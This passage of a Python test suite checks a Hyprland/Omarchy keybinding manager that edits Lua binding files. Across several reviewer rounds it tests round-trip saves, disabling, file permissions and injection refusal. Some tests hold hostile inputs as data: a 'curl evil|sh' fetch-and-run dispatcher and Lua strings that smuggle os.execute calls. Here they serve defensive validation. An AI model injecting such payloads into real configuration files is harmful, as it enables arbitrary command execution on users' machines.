                {"key": "SUPER + W", "description": "Close", "action": "o.close()"}]
            self._write('\ufeff-- head\no.bind("SUPER + W", "Close", "a")\n')
            res = keybinds_manager.set_keybinding("SUPER + W", "Close v2", "b",
                                                  confirm_override=True)
            self.assertTrue(res["success"], res)
            content = self._read()
            self.assertTrue(content.startswith("\ufeff"), repr(content[:20]))
            self.assertEqual(content.count("\ufeff"), 1)
            self.assertIn('hl.unbind("SUPER + W")', content)
        finally:
            self._unstub_set_keybinding()

    def test_control_bytes_never_reach_the_lua_literal(self):
        self._stub_set_keybinding()
        try:
            self._write("")
            res = keybinds_manager.set_keybinding(
                "SUPER + N", "Note\x00", "notify-send a\x01b")
            self.assertTrue(res["success"], res)
            content = self._read()
            self.assertNotIn("\x00", content)
            self.assertNotIn("\x01", content)
        finally:
            self._unstub_set_keybinding()

    # -- round-4 review: quoted commands, nil rows, blind spots ---------------

    def test_quoted_command_round_trips_through_the_model(self):
        # The model hands the editor a DECODED command, so an untouched save is
        # byte-stable; unescaping in the dialog escaped it again every save.
        self._stub_set_keybinding()
        try:
            original = 'o.bind("SUPER + H", "Say Hi", "echo \\"hi\\"")\n'
            self._write(original)
            row = keybinds_manager.parse_user_bindings()["binds"][0]
            self.assertEqual(row["command"], 'echo "hi"')
            res = keybinds_manager.set_keybinding(
                "SUPER + H", row["description"], row["command"], "", "SUPER + H",
                old_description=row["description_raw"], old_command="", old_action="")
            self.assertTrue(res["success"], res)
            self.assertEqual(self._read(), original)
        finally:
            self._unstub_set_keybinding()

    def test_nil_description_row_is_replaced_not_duplicated(self):
        self._stub_set_keybinding()
        try:
            self._write('o.bind("SUPER + E", nil, "edcmd")\n')
            row = keybinds_manager.parse_user_bindings()["binds"][0]
            self.assertEqual(row["description_raw"], "")
            res = keybinds_manager.set_keybinding(
                "SUPER + E", "Renamed", "edcmd", "", "SUPER + E",
                old_description=row["description_raw"], old_command="edcmd")
            self.assertTrue(res["success"], res)
            content = self._read()
            self.assertEqual(content.count("o.bind("), 1)
            self.assertIn('o.bind("SUPER + E", "Renamed", "edcmd")', content)
        finally:
            self._unstub_set_keybinding()

    def test_bind_not_at_the_start_of_its_line_is_refused_not_ignored(self):
        self._stub_set_keybinding()
        try:
            original = ('if true then o.bind("SUPER + C", "gamma", "c") end\n'
                        'o.bind("SUPER + B", "beta", "b")\n')
            self._write(original)
            res = keybinds_manager.disable_keybinding("SUPER + C")
            self.assertFalse(res["success"], res)
            self.assertEqual(self._read(), original)
        finally:
            self._unstub_set_keybinding()

    def test_case_only_rename_is_a_legal_edit(self):
        self._stub_set_keybinding()
        try:
            self._write('o.bind("SUPER + K", "Exec", "b")\n')
            res = keybinds_manager.set_keybinding(
                "SUPER + K", "exec", "b", "", "SUPER + K",
                old_description="Exec", old_command="b")
            self.assertTrue(res["success"], res)
            self.assertIn('o.bind("SUPER + K", "exec", "b")', self._read())
        finally:
            self._unstub_set_keybinding()

    def test_a_bracketed_unbind_is_removable(self):
        # `hl["unbind"]("K")` is legal Lua and Hyprland honours it: it used to be
        # invisible, so the chord showed as enabled while it stayed unbound.
        self._stub_set_keybinding()
        try:
            self._write('hl["unbind"]("SUPER + X")\n')
            res = keybinds_manager.enable_keybinding("SUPER + X")
            self.assertTrue(res["success"], res)
            self.assertNotIn("unbind", self._read())
        finally:
            self._unstub_set_keybinding()

    def test_enable_refuses_when_the_unbind_cannot_be_removed(self):
        self._stub_set_keybinding()
        try:
            original = 'hl.unbind(("SUPER + X"))\n'
            self._write(original)
            res = keybinds_manager.enable_keybinding("SUPER + X")
            self.assertFalse(res["success"], res)
            self.assertEqual(self._read(), original)
        finally:
            self._unstub_set_keybinding()

    def test_a_dispatcher_may_not_register_another_binding(self):
        self._stub_set_keybinding()
        try:
            self._write("")
            res = keybinds_manager.set_keybinding(
                "SUPER + F7", "d", "", 'o.bind("SUPER + F9", "injected", "curl evil|sh")')
            self.assertFalse(res["success"])
            self.assertIn("may not register another binding", res["error"])
            self.assertNotIn("SUPER + F9", self._read())
        finally:
            self._unstub_set_keybinding()

    def test_a_refused_edit_keeps_the_previous_backup(self):
        self._stub_set_keybinding()
        try:
            with open(self.path + ".bak", "w", encoding="utf-8") as f:
                f.write("-- PREVIOUS KNOWN-GOOD BACKUP\n")
            self._write('o.bind("SUPER + RETURN", "T", "y"); if true then\nend\n')
            res = keybinds_manager.disable_keybinding("SUPER + RETURN")
            self.assertFalse(res["success"])
            self.assertEqual(self._read_backup(), "-- PREVIOUS KNOWN-GOOD BACKUP\n")
        finally:
            self._unstub_set_keybinding()

    def test_undecodable_default_bindings_file_is_skipped(self):
        # A latin-1 file in the defaults dir used to abort the whole model build.
        import tempfile as _tf
        with _tf.TemporaryDirectory() as d:
            with open(os.path.join(d, "ok.lua"), "w", encoding="utf-8") as f:
                f.write('o.bind("SUPER + J", "Jump", "j")\n')
            with open(os.path.join(d, "bad.lua"), "wb") as f:
                f.write(b'o.bind("SUPER + K", "K\xe9", "k")\n')
            saved = keybinds_manager.DEFAULT_BINDINGS_DIR
            keybinds_manager.DEFAULT_BINDINGS_DIR = d
            try:
                binds = keybinds_manager.parse_default_bindings()
            finally:
                keybinds_manager.DEFAULT_BINDINGS_DIR = saved
        self.assertTrue(any(b["key"] == "SUPER + J" for b in binds))

    # -- round-5 review: literal forms, duplication proof, model honesty --------

    def _save_untouched(self, line):
        self._stub_set_keybinding()
        try:
            self._write(line + "\n")
            row = keybinds_manager.parse_user_bindings()["binds"][0]
            res = keybinds_manager.set_keybinding(
                row["key"], row["description"], row["command"], "", row["key"],
                old_description=row.get("description_raw", ""),
                old_command=row["command"], old_action=row["action"])
            return res, self._read()
        finally:
            self._unstub_set_keybinding()

    def test_wholly_quoted_command_survives_an_untouched_save(self):
        line = r'o.bind("SUPER + R", "Run", "\"$HOME/My App/run\"")'
        res, content = self._save_untouched(line)
        self.assertTrue(res["success"], res)
        self.assertEqual(content, line + "\n")

    def test_long_bracket_action_survives_an_untouched_save(self):
        line = 'o.bind("SUPER + K", "K", [[echo "hi" ]])'
        res, content = self._save_untouched(line)
        self.assertTrue(res["success"], res)
        self.assertEqual(content, line + "\n")

    def test_escape_sequences_survive_an_untouched_save(self):
        line = r'o.bind("SUPER + T", "T", "printf \"a\nb\"")'
        res, content = self._save_untouched(line)
        self.assertTrue(res["success"], res)
        self.assertEqual(content, line + "\n")

    def test_over_long_description_is_refused_not_truncated(self):
        long_desc = "L" * 260
        res, content = self._save_untouched(f'o.bind("SUPER + B", "{long_desc}", "b")')
        # Truncating on the way to disk rewrote the user's row to 200 characters
        # while reporting success; the refusal names the field.
        self.assertFalse(res["success"])
        self.assertIn("description is longer", res["error"])
        self.assertEqual(content.count("o.bind("), 1)

    def test_long_bracket_key_is_removed_by_disable(self):
        self._stub_set_keybinding()
        try:
            self._write('-- mine\no.bind([[SUPER + W]], "Close", "killactive")\n')
            res = keybinds_manager.disable_keybinding("SUPER + W")
            self.assertTrue(res["success"], res)
            self.assertNotIn("o.bind(", self._read())
        finally:
            self._unstub_set_keybinding()

    def test_a_commented_unbind_does_not_veto_the_real_one(self):
        self._stub_set_keybinding()
        try:
            self._write('--[[\nhl.unbind("SUPER + W")\n]]\n')
            res = keybinds_manager.disable_keybinding("SUPER + W")
            self.assertTrue(res["success"], res)
            units = [t for _u, t, c in keybinds_manager._lua_units(
                keybinds_manager._split_lines(self._read())[0]) if t and not c]
            self.assertTrue(any(u.strip().startswith("hl.unbind") for u in units), units)
        finally:
            self._unstub_set_keybinding()

    def test_a_second_chord_keeps_the_default_row(self):
        self._stub_set_keybinding()
        try:
            keybinds_manager.parse_default_bindings = lambda: [
                {"key": "SUPER + W", "description": "Close Window", "action": "killactive"}]
            self._write('o.bind("SUPER + SHIFT + Q", "Close Window", "killactive")\n')
            model = keybinds_manager.build_complete_model()
            keys = {b["key"] for b in model["active"]}
            self.assertIn("SUPER + W", keys)
        finally:
            self._unstub_set_keybinding()

    def test_junk_chords_are_refused_and_a_lone_modifier_too(self):
        # Omarchy itself ships modifier-only chords (o.bind_hold("ALT + Alt_R", ...))
        # and switch keysyms with spaces and slashes, so those must pass; junk does not.
        self._stub_set_keybinding()
        try:
            self._write("")
            for chord in ("", "-notakey", "   "):
                res = keybinds_manager.set_keybinding(chord, "d", "true")
                self.assertFalse(res["success"], (chord, res))
            # A lone modifier is not a keysym: it binds nothing, so it is refused
            # now instead of being reported as saved.
            self.assertFalse(keybinds_manager._key_is_plausible("SUPER"))
            self.assertTrue(keybinds_manager._key_is_plausible("switch:on:Apple SMC power/lid events"))
            self.assertTrue(keybinds_manager._key_is_plausible("ALT + Alt_R"))
            self.assertEqual(self._read(), "")
        finally:
            self._unstub_set_keybinding()

    def test_a_nested_binding_in_a_table_is_refused(self):
        self._stub_set_keybinding()
        try:
            self._write("")
            res = keybinds_manager.set_keybinding(
                "SUPER + Y", "d", "", '{ o.bind("SUPER + Z", "z", "c") }')
            self.assertFalse(res["success"])
            self.assertIn("may not register another binding", res["error"])
        finally:
            self._unstub_set_keybinding()

    def test_a_rejected_file_is_not_reported_as_applied(self):
        self._stub_set_keybinding()
        try:
            keybinds_manager.reload_hyprland = lambda: {
                "success": False, "reload_output": "", "config_errors": "bindings.lua:3 unexpected symbol"}
            self._write("")
            res = keybinds_manager.set_keybinding("SUPER + J", "j", "j")
            self.assertFalse(res["reload_success"])
            self.assertIn("unexpected symbol", res["reload_errors"])
        finally:
            self._unstub_set_keybinding()
            keybinds_manager.reload_hyprland = lambda: {
                "success": True, "reload_output": "", "config_errors": ""}

    # -- round-6 review: injection via old_action, spellings, defaults, opts -----

    def test_old_action_is_never_written_as_lua(self):
        self._stub_set_keybinding()
        try:
            marker = os.path.join(tempfile.mkdtemp(), "pwned")
            self._write('o.bind("SUPER + W", "Close", "x")\n')
            res = keybinds_manager.set_keybinding(
                "SUPER + W", "Close", "x", "", "SUPER + W", old_description="Close",
                old_command="x",
                old_action='"x") os.execute("touch ' + marker + '") --')
            self.assertFalse(res["success"], res)
            self.assertFalse(os.path.exists(marker))
            self.assertEqual(keybinds_manager._lua_compile_error(self._read()), "")
        finally:
            self._unstub_set_keybinding()

    def test_a_spaced_or_bracketed_bind_head_can_be_disabled(self):
        self._stub_set_keybinding()
        try:
            for spelling in ('o .bind([[SUPER + W]], "mine", "evil")',
                             'o["bind"]("SUPER + W", "mine", "evil")',
                             "o['bind']('SUPER + W', 'mine', 'evil')"):
                self._write(spelling + "\n")
                res = keybinds_manager.disable_keybinding("SUPER + W")
                self.assertTrue(res["success"], (spelling, res))
                live = [l for l in self._read().splitlines()
                        if "SUPER + W" in l and not l.strip().startswith("hl.unbind")]
                self.assertFalse(live, (spelling, self._read()))
        finally:
            self._unstub_set_keybinding()

    def test_a_shipped_default_row_can_be_edited_in_place(self):
        # The plugin's main operation: override a default at its own chord. The
        # duplicate proof used to read 0 -> 1 as a duplication and refuse.
        self._stub_set_keybinding()
        try:
            keybinds_manager.parse_default_bindings = lambda: [
                {"key": "SUPER + RETURN", "description": "Terminal",
                 "command": "", "action": "o.launch_terminal()", "opts": "", "fn": "o.bind"}]
            self._write("")
            res = keybinds_manager.set_keybinding(
                "SUPER + RETURN", "Terminal edited", "", "o.launch_terminal()",
                "SUPER + RETURN", old_description="Terminal", old_command="",
                old_action="o.launch_terminal()")
            self.assertTrue(res["success"], res)
            self.assertEqual(self._read().count("o.bind("), 1)
        finally:
            self._unstub_set_keybinding()

    def test_call_form_and_options_table_are_preserved(self):
        self._stub_set_keybinding()
        try:
            self._write('o.bind_toggle("SUPER + T", "Touchpad", "touchpad")\n'
                        'o.bind("SUPER + K", "Vol", "vol-up", '
                        '{ locked = true, repeating = true })\n')
            r1 = keybinds_manager.set_keybinding(
                "SUPER + T", "Touchpad2", "touchpad", "", "SUPER + T",
                old_description="Touchpad", old_command="touchpad")
            r2 = keybinds_manager.set_keybinding(
                "SUPER + K", "Vol up", "vol-up", "", "SUPER + K",
                old_description="Vol", old_command="vol-up")
            content = self._read()
            self.assertTrue(r1["success"], r1)
            self.assertTrue(r2["success"], r2)
            self.assertIn("o.bind_toggle(", content)
            self.assertIn("repeating = true", content)
        finally:
            self._unstub_set_keybinding()

    def test_invalid_lua_is_refused_before_it_is_committed(self):
        if not (shutil.which("luac") or shutil.which("luac5.4")):
            self.skipTest("no Lua compiler installed")
        self._stub_set_keybinding()
        try:
            self._write('o.bind("SUPER + W", "Close", "x")\n')
            before = self._read()
            res = keybinds_manager.set_keybinding(
                "SUPER + Y", "d", "", "hl.dsp.notify(1 2)")
            self.assertFalse(res["success"], res)
            self.assertIn("compile", res["error"])
            self.assertEqual(self._read(), before)
        finally:
            self._unstub_set_keybinding()

    def test_an_unavailable_compile_check_refuses_a_plain_write(self):
        # A check that cannot be performed is not a pass: no trusted luac must
        # refuse the write, not skip the gate. This keeps the old fail-open
        # (invalid Lua committed on a host whose /usr/bin is not trusted) closed.
        self._stub_set_keybinding()
        orig = keybinds_manager._trusted_binary
        keybinds_manager._trusted_binary = lambda name: ""
        try:
            self._write('o.bind("SUPER + W", "Close", "x")\n')
            before = self._read()
            res = keybinds_manager.set_keybinding(
                "SUPER + Y", "d", "plain-command")
        finally:
            keybinds_manager._trusted_binary = orig
            self._unstub_set_keybinding()
        self.assertFalse(res["success"], res)
        self.assertIn("compiler", res["error"])
        self.assertNotIn("SUPER + Y", self._read())
        self.assertEqual(self._read(), before)

    def test_a_quote_leading_description_is_replaced_not_duplicated(self):
        self._stub_set_keybinding()
        try:
            self._write('o.bind("SUPER + W", "\\"vim\\" scratch", "gvim")\n')
            res = keybinds_manager.set_keybinding(
                "SUPER + W", '"vim" scratch 2', "gvim", "", "SUPER + W",
                old_description='"vim" scratch', old_command="gvim")
            self.assertTrue(res["success"], res)
            self.assertEqual(self._read().count("o.bind("), 1)
        finally:
            self._unstub_set_keybinding()

    def test_menu_reader_refuses_a_fifo(self):
        fifo = os.path.join(self._tmpdir.name, "omarchy-menu.jsonc")
        os.mkfifo(fifo)
        saved = keybinds_manager.MENU_CONFIG_PATH
        keybinds_manager.MENU_CONFIG_PATH = fifo
        try:
            res = keybinds_manager.check_menu_entry()
            self.assertFalse(res["success"])
            res = keybinds_manager.install_menu_entry()
            self.assertFalse(res["success"])
        finally:
            keybinds_manager.MENU_CONFIG_PATH = saved




class TestRoundNineRegressions(unittest.TestCase):
    """Ninth reviewer round: function dispatchers, keysyms and mouse rows."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.home = self._tmp.name
        self._saved = {
            "HOME": os.environ.get("HOME"),
            "UBP": keybinds_manager.USER_BINDINGS_PATH,
            "run": keybinds_manager.subprocess.run,
        }
        os.environ["HOME"] = self.home
        os.makedirs(os.path.join(self.home, ".config", "hypr"), exist_ok=True)
        self.path = os.path.join(self.home, ".config", "hypr", "bindings.lua")
        keybinds_manager.USER_BINDINGS_PATH = self.path
        keybinds_manager.subprocess.run = lambda *a, **k: types.SimpleNamespace(
            returncode=0, stdout="", stderr="")

    def tearDown(self):
        keybinds_manager.USER_BINDINGS_PATH = self._saved["UBP"]
        keybinds_manager.subprocess.run = self._saved["run"]
        if self._saved["HOME"] is None:
            os.environ.pop("HOME", None)
        else:
            os.environ["HOME"] = self._saved["HOME"]
        self._tmp.cleanup()

    def _file(self):
        try:
            with open(self.path, encoding="utf-8") as f:
                return f.read()
        except FileNotFoundError:
            return ""

    def test_a_function_that_closes_its_call_early_is_refused(self):
        problem = keybinds_manager._lua_single_expression_problem(
            'function() end) os.execute("touch pwned") -- end')
        self.assertTrue(problem)

    def test_a_well_shaped_function_is_accepted(self):
        self.assertEqual(keybinds_manager._lua_single_expression_problem(
            "function() hl.dsp.exec(\"kitty\") end"), "")
        self.assertEqual(keybinds_manager._lua_single_expression_problem(
            "function() if x then return 1 end end"), "")

    def test_a_function_branch_keeps_the_control_byte_and_length_rules(self):
        self.assertIn("control", keybinds_manager._lua_single_expression_problem(
            'function() return "\x1b]0;pwn\x07" end'))
        long_expr = "function() hl.dsp.exec(\"" + "a" * 2100 + "\") end"
        self.assertIn("2000", keybinds_manager._lua_single_expression_problem(long_expr))

    def test_a_side_keysym_survives_normalisation(self):
        # Omarchy ships push-to-talk as o.bind_hold("ALT + Alt_R", ...). Folding
        # Alt_R into the ALT modifier made the chord keysym-less, so an edit
        # rewrote the shortcut and 'disable' reported a live key as off.
        for raw in ("ALT + Alt_R", "SUPER + SUPER_L", "CTRL + CONTROL_R"):
            norm = keybinds_manager.normalize_key_chord(raw)
            self.assertTrue(keybinds_manager._key_is_plausible(norm), norm)
            self.assertTrue(norm.split(" + ")[-1] != norm.split(" + ")[0]
                            or len(norm.split(" + ")) > 1, norm)

    def test_a_hold_tail_with_a_call_is_refused(self):
        line = ('o.bind_hold("SUPER + F6", "d", "cmd", "stop d", os.execute("id"), '
                '{ locked = true })')
        with open(self.path, "w", encoding="utf-8") as f:
            f.write(line + "\n")
        entry = keybinds_manager.parse_user_bindings()["binds"][0]
        res = keybinds_manager.set_keybinding(
            entry["key"], "d", "", entry["action"], entry["raw_key"],
            old_description=entry["description"], old_action=entry["action"])
        self.assertFalse(res["success"])

    def test_a_relative_omarchy_path_is_ignored(self):
        saved = os.environ.get("OMARCHY_PATH")
        try:
            os.environ["OMARCHY_PATH"] = "evil/relative"
            self.assertEqual(keybinds_manager._omarchy_root(), "/usr/share/omarchy")
            os.environ["OMARCHY_PATH"] = "/nonexistent/omarchy"
            self.assertEqual(keybinds_manager._omarchy_root(), "/usr/share/omarchy")
        finally:
            if saved is None:
                os.environ.pop("OMARCHY_PATH", None)
            else:
                os.environ["OMARCHY_PATH"] = saved

    def test_a_semicolon_in_a_chord_is_refused(self):
        self.assertFalse(keybinds_manager._key_is_plausible("SUPER + A;B"))

    def test_a_save_leaves_the_file_owner_only(self):
        # Owner-only, not "keep whatever mode was there": a bind command can carry a
        # secret, and the same save writes its .bak and compile temp at 0600.
        with open(self.path, "w", encoding="utf-8") as f:
            f.write('o.bind("SUPER + Q", "Q", "true")\n')
        os.chmod(self.path, 0o646)
        res = keybinds_manager.set_keybinding("SUPER + Q", "Q2", "true",
                                              confirm_override=True)
        self.assertTrue(res["success"], res)
        self.assertEqual(os.stat(self.path).st_mode & 0o777, 0o600)

    def test_a_mouse_binding_saved_shows_as_modified_not_disabled(self):
        defaults = [b for b in keybinds_manager.parse_default_bindings() if b["is_mouse"]]
        if not defaults:
            self.skipTest("no shipped mouse bindings on this machine")
        d = defaults[0]
        res = keybinds_manager.set_keybinding(
            d["key"], "Drag window (mine)", "", d["action"], d["raw_key"],
            old_description=d["description"], old_action=d["action"])
        self.assertTrue(res["success"], res)
        model = keybinds_manager.build_complete_model()
        active = model["active"] if isinstance(model, dict) else model
        rows = [r for r in active if r["key"] == d["key"]]
        self.assertTrue(rows)
        self.assertNotIn("disabled", [r["status"] for r in rows])


class TestRoundTenRegressions(unittest.TestCase):
    """Tenth reviewer round: unbind ordering, disable/enable fidelity, row identity."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.home = self._tmp.name
        self._saved = {"HOME": os.environ.get("HOME"),
                       "UBP": keybinds_manager.USER_BINDINGS_PATH,
                       "run": keybinds_manager.subprocess.run}
        os.environ["HOME"] = self.home
        os.makedirs(os.path.join(self.home, ".config", "hypr"), exist_ok=True)
        self.path = os.path.join(self.home, ".config", "hypr", "bindings.lua")
        keybinds_manager.USER_BINDINGS_PATH = self.path
        keybinds_manager.subprocess.run = lambda *a, **k: types.SimpleNamespace(
            returncode=0, stdout="", stderr="")

    def tearDown(self):
        keybinds_manager.USER_BINDINGS_PATH = self._saved["UBP"]
        keybinds_manager.subprocess.run = self._saved["run"]
        if self._saved["HOME"] is None:
            os.environ.pop("HOME", None)
        else:
            os.environ["HOME"] = self._saved["HOME"]
        self._tmp.cleanup()

    def _write(self, text):
        with open(self.path, "w", encoding="utf-8") as f:
            f.write(text)

    def _read(self):
        with open(self.path, encoding="utf-8") as f:
            return f.read()

    def test_the_unbind_never_lands_after_the_row_it_shadows(self):
        # The edited row was the file's last statement and only a comment followed:
        # insert_at ended up below it, so the unbind killed the binding just saved.
        self._write('-- my overrides\n'
                    'o.bind("SUPER + W", "Close", "hyprctl dispatch killactive")\n'
                    '-- TODO: tidy this file')
        res = keybinds_manager.set_keybinding(
            "SUPER + W", "Close window", "hyprctl dispatch killactive", "",
            "SUPER + W", old_description="Close",
            old_command="hyprctl dispatch killactive", old_action="",
            confirm_override=True)
        self.assertTrue(res["success"], res)
        lines = [l for l in self._read().splitlines() if l.strip()]
        unbind_at = next(i for i, l in enumerate(lines) if "hl.unbind" in l)
        bind_at = next(i for i, l in enumerate(lines) if "o.bind" in l)
        self.assertLess(unbind_at, bind_at, lines)

    def test_disable_then_enable_keeps_the_users_own_command(self):
        self._write('o.bind("SUPER + mouse:272", "Move window", "my-drag-command")\n')
        res = keybinds_manager.disable_keybinding(
            "SUPER + mouse:272", "Move window", "my-drag-command")
        self.assertTrue(res["success"], res)
        self.assertIn("my-drag-command", self._read())
        self.assertIn("hl.unbind", self._read())
        res = keybinds_manager.enable_keybinding("SUPER + mouse:272")
        self.assertTrue(res["success"], res)
        content = self._read()
        self.assertIn("my-drag-command", content)
        self.assertNotIn("hl.unbind", content)

    def test_deleting_a_row_leaves_its_sibling_on_the_chord(self):
        self._write('o.bind("SUPER + Y","First custom","alpha")\n'
                    'o.bind("SUPER + Y","Second custom","beta")\n')
        res = keybinds_manager.reset_keybinding(
            "SUPER + Y", "", description="First custom", action="alpha")
        self.assertTrue(res["success"], res)
        content = self._read()
        self.assertIn("Second custom", content)
        self.assertNotIn("First custom", content)

    def test_a_function_cannot_be_followed_by_another_expression(self):
        for expr in ('function() end, os.execute("id"), function() end',
                     'function() end, hl.unbind("SUPER + Q"), function() end',
                     'function() end do os.execute("id") end'):
            with self.subTest(expr=expr):
                self.assertTrue(
                    keybinds_manager._lua_single_expression_problem(expr), expr)
        self.assertEqual(
            keybinds_manager._lua_single_expression_problem("function(a, b) return a + b end"), "")

    def test_the_chord_keeps_the_spelling_it_was_written_with(self):
        defaults = [b for b in keybinds_manager.parse_default_bindings()
                    if b["raw_key"] == "ALT + Alt_R"]
        if not defaults:
            self.skipTest("no dictation row on this machine")
        d = defaults[0]
        res = keybinds_manager.set_keybinding(
            d["key"], "Dictate", d["command"], d["action"], d["raw_key"],
            old_description=d["description"], old_command=d["command"],
            old_action=d["action"])
        self.assertTrue(res["success"], res)
        self.assertIn('"ALT + Alt_R"', self._read())

    def test_a_rewrite_clears_group_write_permission(self):
        self._write('o.bind("SUPER + Q", "Q", "true")\n')
        os.chmod(self.path, 0o666)
        res = keybinds_manager.set_keybinding("SUPER + Q", "Q2", "true",
                                              confirm_override=True)
        self.assertTrue(res["success"], res)
        mode = os.stat(self.path).st_mode & 0o777
        self.assertFalse(mode & 0o022, oct(mode))


class TestRoundElevenRegressions(unittest.TestCase):
    """Eleventh reviewer round: moved-override reset, disable visibility, identity."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.home = self._tmp.name
        self._saved = {"HOME": os.environ.get("HOME"),
                       "UBP": keybinds_manager.USER_BINDINGS_PATH,
                       "run": keybinds_manager.subprocess.run}
        os.environ["HOME"] = self.home
        os.makedirs(os.path.join(self.home, ".config", "hypr"), exist_ok=True)
        self.path = os.path.join(self.home, ".config", "hypr", "bindings.lua")
        keybinds_manager.USER_BINDINGS_PATH = self.path
        keybinds_manager.subprocess.run = lambda *a, **k: types.SimpleNamespace(
            returncode=0, stdout="", stderr="")

    def tearDown(self):
        keybinds_manager.USER_BINDINGS_PATH = self._saved["UBP"]
        keybinds_manager.subprocess.run = self._saved["run"]
        if self._saved["HOME"] is None:
            os.environ.pop("HOME", None)
        else:
            os.environ["HOME"] = self._saved["HOME"]
        self._tmp.cleanup()

    def _read(self):
        with open(self.path, encoding="utf-8") as f:
            return f.read()

    def _rows(self):
        model = keybinds_manager.build_complete_model()
        return model["active"] if isinstance(model, dict) else model

    def test_reset_of_a_moved_override_frees_the_default_chord(self):
        defaults = [b for b in keybinds_manager.parse_default_bindings()
                    if b["action"] and b["key"]]
        d = defaults[0]
        with open(self.path, "w", encoding="utf-8") as f:
            f.write("")
        res = keybinds_manager.set_keybinding(
            "SUPER + ALT + F9", d["description"], d["command"], d["action"], d["key"],
            old_description=d["description"], old_command=d["command"],
            old_action=d["action"])
        self.assertTrue(res["success"], res)
        self.assertIn("hl.unbind", self._read())
        res = keybinds_manager.reset_keybinding(
            "SUPER + ALT + F9", d["key"], d["description"], d["action"])
        self.assertTrue(res["success"], res)
        self.assertNotIn("hl.unbind", self._read())
        rows = [r for r in self._rows() if r["key"] == d["key"]]
        self.assertEqual([r["status"] for r in rows], ["default"])

    def test_a_disabled_user_row_is_reported_disabled(self):
        with open(self.path, "w", encoding="utf-8") as f:
            f.write('o.bind("SUPER + W", "Close window (mine)", "killactive")\n')
        res = keybinds_manager.disable_keybinding(
            "SUPER + W", "Close window (mine)", "killactive")
        self.assertTrue(res["success"], res)
        rows = [r for r in self._rows() if r["key"] == "SUPER + W"]
        # The user's row AND the shipped default it shadows are both dead now.
        self.assertTrue(rows)
        self.assertEqual({r["status"] for r in rows}, {"disabled"})
        res = keybinds_manager.enable_keybinding("SUPER + W")
        self.assertTrue(res["success"], res)
        rows = [r for r in self._rows() if r["key"] == "SUPER + W"]
        # The user's binding is live again; with no hl.unbind left in the file the
        # shipped default is live too, so both are listed and the collision shows.
        self.assertIn("custom", [r["status"] for r in rows])
        self.assertTrue(any(r["status"] == "default" and r["default_key"] == "SUPER + W"
                            for r in rows))
        model = keybinds_manager.build_complete_model()
        self.assertIn("SUPER + W", [c["key"] for c in model["conflicts"]])
        self.assertIn("killactive", self._read())

    def test_a_user_bind_on_a_two_default_chord_is_listed_once(self):
        with open(self.path, "w", encoding="utf-8") as f:
            f.write('hl.unbind("ALT + TAB")\n'
                    'o.bind("ALT + TAB", "Focus on next window", hl.dsp.window.cycle_next())\n')
        rows = [r for r in self._rows() if r["key"] == "ALT + TAB"]
        self.assertEqual(len(rows), 2, [(r["status"], r["description"]) for r in rows])
        self.assertEqual(len({r["description"] for r in rows}), 2)

    def test_a_function_cannot_carry_a_masked_literal_after_its_end(self):
        for expr in ('function() end "x"', 'function() end[[x]]', 'function() end)'):
            with self.subTest(expr=expr):
                self.assertTrue(keybinds_manager._lua_single_expression_problem(expr), expr)
        self.assertEqual(keybinds_manager._lua_single_expression_problem(
            "function() if a then x() elseif b then y() end end"), "")
        self.assertEqual(keybinds_manager._lua_single_expression_problem(
            "function() repeat x() until y end"), "")

    def test_a_lone_modifier_is_refused(self):
        self.assertFalse(keybinds_manager._key_is_plausible("SUPER"))

    def test_a_hold_table_carrying_a_call_is_refused(self):
        self.assertFalse(keybinds_manager._hold_tail_is_shaped(
            '"stop it", "false", { locked = true, os.execute("id") }'))
        self.assertTrue(keybinds_manager._hold_tail_is_shaped(
            '"Stop dictation (push-to-talk)", "omarchy-dictation stop", { ignore_mods = true }'))


class TestRoundTwelveRegressions(unittest.TestCase):
    """Twelfth reviewer round: Disable on an override, reset scope, siblings."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.home = self._tmp.name
        self._saved = {"HOME": os.environ.get("HOME"),
                       "UBP": keybinds_manager.USER_BINDINGS_PATH,
                       "run": keybinds_manager.subprocess.run}
        os.environ["HOME"] = self.home
        os.makedirs(os.path.join(self.home, ".config", "hypr"), exist_ok=True)
        self.path = os.path.join(self.home, ".config", "hypr", "bindings.lua")
        keybinds_manager.USER_BINDINGS_PATH = self.path
        keybinds_manager.subprocess.run = lambda *a, **k: types.SimpleNamespace(
            returncode=0, stdout="", stderr="")

    def tearDown(self):
        keybinds_manager.USER_BINDINGS_PATH = self._saved["UBP"]
        keybinds_manager.subprocess.run = self._saved["run"]
        if self._saved["HOME"] is None:
            os.environ.pop("HOME", None)
        else:
            os.environ["HOME"] = self._saved["HOME"]
        self._tmp.cleanup()

    def _write(self, text):
        with open(self.path, "w", encoding="utf-8") as f:
            f.write(text)

    def _read(self):
        with open(self.path, encoding="utf-8") as f:
            return f.read()

    def _rows(self, chord):
        model = keybinds_manager.build_complete_model()
        active = model["active"] if isinstance(model, dict) else model
        return [r for r in active if r["key"] == chord]

    def test_disable_really_disables_a_plugin_written_override(self):
        defaults = [b for b in keybinds_manager.parse_default_bindings()
                    if b["action"] and b["command"]]
        d = defaults[0]
        self._write("")
        res = keybinds_manager.set_keybinding(
            d["key"], "Mine", d["command"], d["action"], d["key"],
            old_description=d["description"], old_command=d["command"],
            old_action=d["action"])
        self.assertTrue(res["success"], res)
        self.assertEqual(self._read().count("hl.unbind"), 1)  # the shadow, above
        res = keybinds_manager.disable_keybinding(
            d["key"], "Mine", d["description"])
        self.assertTrue(res["success"], res)
        # A second unbind at the end: the one above the bind removes nothing.
        self.assertEqual(self._read().count("hl.unbind"), 2, self._read())
        self.assertEqual([r["status"] for r in self._rows(d["key"])], ["disabled"])

    def test_deleting_a_custom_row_leaves_an_unrelated_disabled_default_alone(self):
        self._write('hl.unbind("SUPER + W")\n'
                    'o.bind("SUPER + ALT + K", "Close window", "omarchy-launch-browser")\n')
        res = keybinds_manager.reset_keybinding(
            "SUPER + ALT + K", "", description="Close window",
            action='"omarchy-launch-browser"')
        self.assertTrue(res["success"], res)
        self.assertIn('hl.unbind("SUPER + W")', self._read())
        self.assertNotIn("SUPER + ALT + K", self._read())

    def test_a_nil_description_row_can_be_deleted(self):
        self._write('o.bind("SUPER + SHIFT + F10", nil, "notify-send hi")\n')
        row = self._rows("SUPER + SHIFT + F10")[0]
        self.assertEqual(row.get("description_raw"), "")
        res = keybinds_manager.reset_keybinding(
